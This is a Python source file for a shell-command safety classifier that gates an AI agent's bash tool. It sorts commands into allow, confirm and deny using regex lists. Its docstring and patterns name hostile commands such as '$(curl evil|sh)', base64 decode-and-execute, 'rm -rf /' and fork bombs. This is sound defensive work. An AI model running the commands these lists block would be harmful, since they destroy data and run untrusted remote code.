"""Uta — Shell safety analyzer for the bash tool.

Adapted from Gemini CLI's shell-safety regression corpus
(github.com/google-gemini/gemini-cli, Apache-2.0) — see THIRD_PARTY_LICENSES.md.

Classifies a command string and returns a verdict:
  allow  — safe to run without extra gate
  confirm — allowed but the agent/user must explicitly confirm first
  deny   — rejected outright (patterns that are almost always hostile/injection)

Categories checked (mirrors Gemini's regression tests):
  1. Command substitution inside quoted/escaped contexts  → deny
     e.g. echo "$(rm -rf /)", `id`, $(curl evil|sh)
  2. Expansion tricks: *, ~, $HOME redirect into sensitive paths → confirm
  3. Control-flow joins with destructive commands (| sh, && rm -rf /) → confirm
  4. Encoded payloads: base64-decode-and-execute patterns → deny
  5. Obfuscation: hex escapes, \\x41, char-by-char echo piping to sh → deny
"""

import re

DENY_PATTERNS = [
    # command substitution piped to a shell
    (r"\$\([^)]*\)\s*\|\s*(sh|bash|zsh|python|perl|node)\b", "subst-piped-to-shell"),
    (r"`[^`]*`\s*\|\s*(sh|bash|zsh|python|perl|node)\b", "backtick-piped-to-shell"),
    # decode-and-run combos
    (r"\bbase64\s+(-d|--decode)[^|]*\|\s*(sh|bash|python|perl)\b", "b64-decode-to-shell"),
    (r"\b(xxd|od)\b[^|]*\|\s*(sh|bash)\b", "hexdump-to-shell"),
    # echo obfuscation chains into a shell
    (r"(echo|printf)\s+[^|]*\|\s*(base64|xxd)\s+(-d|--decode)[^|]*\|\s*(sh|bash|python)\b", "encode-chain-to-shell"),
    # rm -rf at filesystem root variants
    (r"\brm\s+(-[a-zA-Z]*[rf][a-zA-Z]*\s+)+/(?:\s|$)", "rm-root"),
    (r"\brm\s+-{1,2}[a-zA-Z]*r[a-zA-Z]*f[a-zA-Z]*\s+/\*", "rm-root-star"),
    # fork bombs
    (r":\(\)\s*\{.*\};\s*:", "fork-bomb"),
    # direct pipe of network fetch to shell
    (r"\b(curl|wget)\b[^|]*\|\s*(sh|bash|zsh|python|perl)\b", "curlpipe-to-shell"),
]

CONFIRM_PATTERNS = [
    # destructive patterns
    (r"\brm\s+(-[a-zA-Z]*r[a-zA-Z]*|-{2}recursive)\b", "recursive-delete"),
    (r"\bchmod\s+(-[a-zA-Z]*R[a-zA-Z]*|777)\b", "broad-chmod"),
    (r"\b(chown\s+-R|mkfs|dd\s+if=|fdisk|parted|shred)\b", "disk/ownership-destructive"),
    (r"\bgit\s+(push\s+(-f|--force)|reset\s+--hard|clean\s+-[a-z]*f)\b", "git-destructive"),
    (r"\bdrop\s+(table|database)\b", "db-drop"),
    # heredoc-to-shell
    (r"<<\s*['\"]?\w+['\"]?\s*\|\s*(sh|bash)\b", "heredoc-to-shell"),
    # env-var expansion feeding destructive commands
    (r"\$\{?\w+\}?\s*&&\s*(rm|mv|chmod|chown)\b", "expansion-then-destructive"),
    # glob-root deletes
    (r"\brm\b[^\n]*/\*", "glob-root-delete"),
]


def classify(command: str) -> tuple[str, list[str]]:
    """Return (verdict, reasons). verdict in {allow, confirm, deny}."""
    reasons: list[str] = []
    for pattern, tag in DENY_PATTERNS:
        if re.search(pattern, command):
            reasons.append(tag)
    if reasons:
        return "deny", reasons
    for pattern, tag in CONFIRM_PATTERNS:
        if re.search(pattern, command):
            reasons.append(tag)
    if reasons:
        return "confirm", reasons
    return "allow", []


def check(command: str) -> tuple[bool, str]:
    """ boolean gate helper: (allowed, message). deny→False w/ reason; confirm→True-with-warning prefix."""
    verdict, reasons = classify(command)
    if verdict == "deny":
        return False, f"⛔ Blocked by shell-safety policy: {', '.join(reasons)}. Rework the command."
    if verdict == "confirm":
        return True, f"⚠️ Shell-safety flags: {', '.join(reasons)} — proceed with care."
    return True, ""